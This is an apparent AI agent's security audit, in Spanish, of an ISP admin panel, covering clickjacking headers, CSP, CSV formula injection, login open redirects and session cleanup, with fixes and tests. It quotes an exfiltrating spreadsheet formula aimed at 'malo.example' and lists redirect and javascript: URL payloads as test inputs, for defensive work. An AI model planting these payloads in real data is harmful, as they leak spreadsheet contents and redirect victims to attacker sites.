# Auditoría de seguridad · panel (`apps/web`) · diciembre 2026

Agente A4, rama `agente/a4-seguridad`. Pedido del PM del 25 dic 2026: «Audita seguridad, implementa,
parchea y estructura» y «Además mejora e implementa».

**Resumen:** no hay nada crítico ni explotable sin credenciales. El panel ya tenía una buena base: sesión
en cookie `HttpOnly` con CSRF solo en memoria, ningún `v-html`, Markdown convertido en datos y
comprobantes con tipo decidido por el contenido en la API. Lo que faltaba era sobre todo defensa en
profundidad: el servidor del panel no ponía ninguna cabecera de seguridad (se podía meter el panel en un
iframe ajeno) y los CSV generados en el navegador no neutralizaban fórmulas.

## Alcance

- Todo `apps/web`: páginas, componentes, composables, utilidades, plugins y el servidor Nitro que sirve la SPA.
- XSS: `v-html`, `innerHTML`, `MarkdownSeguro`/`markdownSeguro.ts`, datos de clientes, routers y notas
  pintados en pantalla, enlaces (`href`, `to`, `window.open`, `location`) construidos con datos e iframes
  con URL de objeto.
- Sesión: dónde vive el token, qué queda al cerrar sesión, exposición a XSS.
- Cabeceras y CSP del servidor del panel; clickjacking.
- Datos sensibles: contraseñas PPPoE, claves Wi-Fi, secretos RADIUS y tokens.
- Redirecciones abiertas tras el login (`?redirect=`), autologin (`/sso/entrar`), autorización de Iris
  y descargas y exportaciones.
- Dependencias del frontend (`pnpm audit --prod`).

Fuera de alcance: la API, el portal y el proxy (Caddy), salvo para trazar de dónde vienen los datos.
Lo que cae ahí está en «Pendiente para otros agentes».

## Modelo de amenazas

| Actor | Desde | Credencial | Qué busca |
| --- | --- | --- | --- |
| Sitio ajeno | Internet | ninguna; la víctima tiene sesión del panel abierta | que la víctima pulse sin saberlo un botón del panel en un iframe (clickjacking) |
| Cliente o tercero que escribe datos | portal, Iris (asistente que registra interesados), importación | ninguna o la del portal | que un nombre o una nota haga algo al verse o al exportarse en el panel |
| Empleado con permisos acotados | panel | usuario propio | ver datos de otro empleado en la misma pestaña, o llevar al admin a una exportación con fórmulas |
| Enlace manipulado | correo o chat | ninguna | llevar a la víctima a otro sitio después del login |

## Hallazgos

| Id | Severidad | Hallazgo | Estado |
| --- | --- | --- | --- |
| PANEL-1 | media | El servidor del panel no pone cabeceras: sin `X-Frame-Options`/`frame-ancestors` (clickjacking) ni CSP | corregido |
| PANEL-2 | media | CSV generados en el navegador (bitácora, cierres de caja, recibos sin factura, listas de importación) sin neutralizar fórmulas | corregido |
| PANEL-3 | baja | `?redirect=` del login acepta `/\host` y `/<TAB>/host`; solo el guardia de Nuxt evitaba la redirección | mejorado |
| PANEL-4 | baja | URLs externas que llegan de la API (SmartOLT, Horus, Iris, conectores del login) se abren sin revisar el esquema en el navegador | mejorado |
| PANEL-5 | baja | Cerrar sesión desde el menú deja en memoria datos de la persona (nombres de clientes, cajas, empresa elegida) | mejorado |
| PANEL-6 | — | Ningún control automático impedía volver a meter `v-html`, `innerHTML` o `javascript:` | mejorado (ESLint) |
| PANEL-7 | — | Plantillas de documentos: el panel solo avisaba de `{{{ }}}` y `{{& }}`; la API (A5) ahora rechaza también `{{= =}}` y `{{> }}` | mejorado (pedido de A5) |
| PANEL-8 | baja | Dependencias: `nuxt` 4.6.1 y `vite` 8.3.4 con avisos; ninguno explotable en el panel desplegado | pendiente (lockfile compartido) |

Revisado sin hallazgo (se deja constancia):

- **Token y sesión:** la sesión es la cookie `HttpOnly` `argos_sesion` de la API; el panel no ve el
  token. El `csrf` vive solo en memoria (`useCsrf`) y se relee con `GET /me`. La cookie vieja
  `argos_token` se borra al arrancar (`plugins/api.ts`). Un XSS no podría robar la sesión, pero sí usarla
  desde la página: por eso PANEL-1 agrega la CSP.
- **XSS:** no hay `v-html`, `innerHTML` ni `document.write` en `app/`. `markdownSeguro.ts` convierte el
  Markdown en datos que la plantilla pinta como texto; los enlaces solo con `http(s)://` (probado con
  `javascript:`, `JAVASCRIPT:`, `data:`, `vbscript:`, `//host` e HTML crudo). Los anuncios validan la
  URL del botón (`urlBotonValida`). `urlGestion` arma siempre `http(s)://<ip>`.
- **Comprobantes del cliente:** la API decide el tipo por la firma del archivo (JPG, PNG, WebP o PDF) y
  responde con ese `Content-Type`, así que la URL de objeto que abre el panel nunca es HTML ni SVG.
- **Datos sensibles:** la contraseña PPPoE solo se pide al hacer clic (`servicios.ver_credenciales`,
  auditado) y se olvida al cambiar la versión del servicio; los tokens de API se muestran una vez y no se
  guardan; el secreto RADIUS y la contraseña de la API del router nunca vuelven de la API (solo
  «quitar» o «cambiar»), con `autocomplete="off"`. `localStorage` solo guarda preferencias (menú,
  tamaño de lista, empresa elegida, última versión vista, routers recientes), nunca datos de clientes ni
  secretos.
- **Autologin y autorización de Iris:** `/sso/entrar` borra el ticket del fragmento antes de canjearlo y
  solo navega a rutas locales; `/integraciones/iris/autorizar` revisa que `redirigir_a` esté dentro del
  Iris aprobado (`destinoDentroDeIris`) antes de salir.

### PANEL-1 · Sin cabeceras de seguridad ni CSP (media, corregido)

**Ruta de ataque.** Un sitio ajeno carga `https://panel.isp/integraciones/iris/autorizar?iris=…` o la
ficha de un servicio en un iframe transparente y convence a un admin con sesión abierta de pulsar
encima («Aprobar», «Suspender», «Anular»). El panel se servía sin `X-Frame-Options` ni
`frame-ancestors` (Nitro en `apps/web` no tenía `server/`, y Caddy reenvía tal cual,
`infra/proxy/Caddyfile`, bloque del panel). Tampoco había CSP: un XSS futuro podría cargar scripts de
cualquier origen.

**Arreglo.**

- `apps/web/server/utils/cabecerasSeguridad.ts`: `X-Frame-Options: DENY`, `X-Content-Type-Options:
  nosniff`, `Referrer-Policy: strict-origin-when-cross-origin` (el valor por defecto de los navegadores,
  explícito) y `Permissions-Policy` sin cámara, micrófono, ubicación, pagos ni USB.
- `server/middleware/0-seguridad.ts` las pone en toda respuesta dinámica sin mirar la ruta (ninguna
  variante `//`, `%2F`, mayúsculas o `/./` la salta), y `routeRules['/**']` en `nuxt.config.ts` las pone en
  los estáticos (`/_nuxt/*`, `favicon.svg`), que Nitro sirve antes del middleware.
- `server/plugins/seguridad.ts`: CSP en cada HTML con el hash de cada script en línea (configuración de
  Nuxt, modo de color, importmap): `script-src 'self' 'sha256-…'; object-src 'none'; base-uri 'self';
  form-action 'self'; frame-ancestors 'none'`. Sin `unsafe-inline` ni `unsafe-eval`. Quita
  `X-Powered-By`. No se fija `default-src`, para no romper la API en otro origen, las imágenes ni las
  vistas previas `blob:`.

**Pruebas.**

- `apps/web/tests/servidor/cabeceras.test.ts` (`pnpm test:servidor`, también dentro de `pnpm test`):
  compila el panel, lo levanta y comprueba las cabeceras, que cada script en línea del HTML tiene su
  hash en la CSP, y que las rutas raras y los estáticos también las llevan. En `main` falla (no hay
  cabeceras).
- `tests/nuxt/seguridadPanel.test.ts` (bloque PANEL-1): la política como función pura.
- Sin cambios para la persona: los 5 flujos críticos de Playwright (`permisos`, `alta-cliente-servicio`,
  `cobro-reactivacion`, `promesa`, `cierre-caja`) pasan contra la compilación de producción con la CSP
  puesta (`PW_BASE_URL=http://127.0.0.1:3404`), y un recorrido por 35 pantallas no registró ninguna
  violación de CSP en la consola.

### PANEL-2 · CSV con fórmulas (media, corregido)

**Ruta de ataque.** Alguien escribe un dato que termina en un CSV que genera el navegador:

- el nombre de un cliente (alta en el panel, importación o un interesado que entra por Iris);
- el motivo de un cierre de caja (lo escribe el cajero);
- el nombre de un usuario o de un token.

Por ejemplo `=HYPERLINK("https://malo.example/?"&A1,"Ver")`. Contabilidad descarga «Recibos», «Cierres» o
la bitácora y lo abre en Excel: la celda se evalúa como fórmula (filtración de datos de la hoja al
hacer clic, o DDE en versiones viejas). La API ya neutralizaba esto en sus exportaciones (`celdaCsv`
de `apps/api/app/billing/reportes/exportar.ts`), pero cuatro CSV se arman en el navegador sin esa regla:

- `pages/bitacora/index.vue`;
- `pages/caja/index.vue`;
- `csvRecibos` de `utils/cajasSinFactura.ts`;
- `textoCsv` de `utils/csv.ts` (listas de importación y de movimientos).

**Arreglo.** `apps/web/app/utils/csv.ts`: `sinFormula` (espejo de la API: antepone `'` a lo que empieza
con `=`, `+`, `-`, `@`, tabulador o retorno, salvo números como `-50.00`) y `celdaCsv`, usadas por los
cuatro.

**Prueba.** `tests/nuxt/seguridadPanel.test.ts` (bloque PANEL-2), con `csvRecibos` sobre un recibo de
los fixtures con el nombre del cliente malicioso. Falla en `main`.

### PANEL-3 · `?redirect=` del login (baja, mejorado)

**Ruta de ataque.** Un enlace `https://panel.isp/login?redirect=/%5Cmalo.example` (o con `%09`). El
login aceptaba cualquier valor que empezara con `/` y no con `//`. El navegador lee `/\host` y
`/<TAB>/host` como `//host`, así que lo único que evitaba la redirección era el guardia de
`navigateTo` de Nuxt (lanza `NUXT_E2001` con un destino externo). El resultado era un error tras
entrar, no una redirección. El autologin (`rutaLocalSegura`) ya rechazaba `\`, pero no el tabulador.

**Arreglo.** `rutaInternaSegura` en `apps/web/app/utils/urlSegura.ts`:

- una sola `/` al inicio;
- sin `\` ni caracteres de control;
- tiene que seguir en el mismo origen al resolverla.

La usan el login y `rutaLocalSegura` del autologin.

**Prueba.** `tests/nuxt/seguridadPanel.test.ts` (bloque PANEL-3), con `https:`, `//`, `/\`, `/\/`, tabulador,
salto de línea, retorno y `javascript:`. Falla en `main`.

### PANEL-4 · URLs externas de la API sin revisar en el navegador (baja, mejorado)

**Ruta de ataque.** Si una URL guardada o devuelta por un sistema conectado llegara como
`javascript:…`, `ULink`/`NuxtLink` la pondría tal cual en el `href` (Nuxt no filtra esquemas en
enlaces). Con `window.open('', '_blank')` y luego `location.replace(url)` (Horus), el script correría en
una pestaña con el origen del panel. Hoy la API valida todas estas URLs:

- SmartOLT con `normalizarUrl`;
- Horus con `urlEntradaValida`;
- Iris con `urlEntradaIrisValida`;
- los conectores del login con `origenDeUrl`.

Así que no es explotable; es la segunda barrera.

**Arreglo.** `urlExternaSegura` en `urlSegura.ts` (solo `http(s)://` sin usuario ni contraseña),
aplicada en:

- «Abrir en SmartOLT» (`ServicioEquipoTarjeta.vue`);
- «Ver en Horus» (`VerEnHorusBoton.vue`, cierra la pestaña y avisa si la URL no sirve);
- «Abrir en Iris» (`AvisosWhatsappIris.vue`, `inventario/por-recuperar/[id].vue`);
- los botones «Entrar desde Iris/Horus» del login.

**Prueba.** `tests/nuxt/seguridadPanel.test.ts` (bloque PANEL-4), con `javascript:` en
mayúsculas, con tabulador y con espacio delante, `data:`, `vbscript:`, credenciales en la URL y rutas
relativas.

### PANEL-5 · Datos en memoria tras cerrar sesión (baja, mejorado)

**Ruta de ataque.** En la ventanilla, un cajero cierra sesión desde el menú y otro empleado entra en
la misma pestaña. `logout()` solo vaciaba usuario, `csrf` y vencimientos. Quedaban en `useState`:

- los nombres de clientes ya vistos (`nombres-clientes`);
- las cajas del cajero anterior (`mi-caja:*`);
- la empresa elegida;
- los accesos rápidos y los contadores.

Solo «No soy yo / Salir» de la ventana de bloqueo limpiaba todo.

**Arreglo.** `useAuth().logout()` navega al login y después vacía todo el estado con
`clearNuxtState(…, { reset: true })`, salvo la marca pública que pinta el login (`apariencia-publica`).

**Prueba.** `tests/nuxt/seguridadPanel.test.ts` (bloque PANEL-5). Falla en `main`.

### PANEL-6 · Verificación automática contra XSS (mejorado)

`apps/web/eslint.config.mjs`, solo para `app/**`. Corre en `pnpm lint` y en CI, y prohíbe:

- `vue/no-v-html`;
- `innerHTML`, `outerHTML`, `insertAdjacentHTML` y `document.write`;
- `no-script-url` (`javascript:`);
- `eval` y `new Function` (la CSP no los permite).

Se comprobó con un componente de prueba que cada regla falla.

### PANEL-7 · Plantillas de documentos con el criterio de la API (mejorado, pedido de A5)

La API rechaza ahora con 422 en `html`, también dentro de secciones (`validarPlantilla`,
`apps/api/app/portal/documentos/render.ts`, rama `agente/a5-seguridad`):

- `{{{ }}}` y `{{& }}` (sin escapar);
- `{{= =}}` (cambio de delimitadores);
- `{{> }}` (parciales).

El panel avisaba solo de los dos primeros. `ETIQUETA_PLANTILLA_PROHIBIDA` y
`MENSAJE_ETIQUETA_PROHIBIDA` en `utils/esquemasConfiguracion.ts` usan el mismo criterio y el mismo
texto. El fixture de la API (`fixtures/documentos/rutas.ts`) responde igual. Sin cambio de
delimitadores toda etiqueta empieza con `{{`, así que revisar el texto equivale a revisar los tokens.

**Prueba.** `tests/nuxt/seguridadPanel.test.ts`, bloque «Plantillas de documentos».

### PANEL-8 · Dependencias (baja, pendiente)

`pnpm audit --prod` reporta para el panel `nuxt`/`@nuxt/nitro-server` 4.6.1 (corregidos en 4.6.4) y
`vite` 8.3.4 (crítico corregido en 8.3.7). Ninguno es explotable en el panel desplegado:

- Avisos de rutas del servidor Nuxt (`routeRules` o middleware saltados con `//`, `%2F`, mayúsculas o
  `/./`): el panel no tenía reglas por ruta. Las cabeceras nuevas van en un middleware que no mira la
  ruta, y la prueba de servidor comprueba esas variantes.
- Server islands, `useHeadSafe` y errores del renderizado en servidor: el panel es SPA (`ssr: false`).
- Avisos del servidor de desarrollo (Vite con RCE expuesto en la red, lectura de archivos): en producción
  corre `node .output/server/index.mjs`. Playwright levanta `nuxt dev` con `--host 127.0.0.1`.

El resto (`undici`, `tar`, `node-forge`, `cross-spawn`…) son de herramientas de compilación o de otras
apps.

**Recomendación.** Subir `nuxt` a ≥ 4.6.4 y `vite` a ≥ 8.3.7 en todo el workspace a la vez (panel y
portal comparten `pnpm-lock.yaml`), con `scripts/integrar.sh`. Lo decide el líder o A6.

## Pendiente para otros agentes

| Para | Qué | Por qué |
| --- | --- | --- |
| A1 (API) | `Cache-Control: no-store` en las respuestas autenticadas de la API, sobre todo `GET /servicios/:id/credenciales`, la creación de tokens y los scripts de router | Hoy solo lo llevan reportes, libros y algunas rutas del portal; el navegador no debería guardar la contraseña PPPoE ni secretos en disco |
| A6 (infra) | HSTS en el bloque del panel y de la API en `infra/proxy/Caddyfile` (el portal ya lo tiene en `Caddyfile.portal`) | El panel solo debe abrirse por HTTPS |
| Líder / A6 | Subir `nuxt` ≥ 4.6.4 y `vite` ≥ 8.3.7 en el workspace (PANEL-8) | Lockfile compartido con el portal |

## Recomendaciones que no se implementaron

- **PANEL-R1 · CSP completa (`default-src`, `connect-src`, `img-src`, `frame-src`).** Requiere conocer
  en el servidor la URL pública de la API (`NUXT_PUBLIC_API_BASE`), la documentación y los orígenes de
  imágenes. Se puede agregar sin cambiar nada visible, pero conviene probarla antes contra el backend
  real en el laboratorio. Primer paso: `Content-Security-Policy-Report-Only`.
- **PANEL-R2 · `Permissions-Policy` y la ubicación.** Hoy el panel no pide la ubicación; si un día se
  agrega «Usar mi ubicación» para las coordenadas del cliente, hay que quitar `geolocation=()`.
- **PANEL-R3 · `Cross-Origin-Opener-Policy`.** Se dejó fuera a propósito. Iris abre
  `/integraciones/iris/autorizar` y el panel abre Horus, Iris y SmartOLT en pestañas; cortar
  `window.opener` puede cambiar esos flujos. Hay que probarlo con Iris antes.

## Verificaciones automáticas nuevas

- `pnpm test` del panel incluye ahora `pnpm test:servidor` (cabeceras y CSP contra la compilación de producción).
- `pnpm lint` falla con `v-html`, `innerHTML`, `insertAdjacentHTML`, `document.write`, `javascript:`, `eval` o `new Function` en `apps/web/app`.
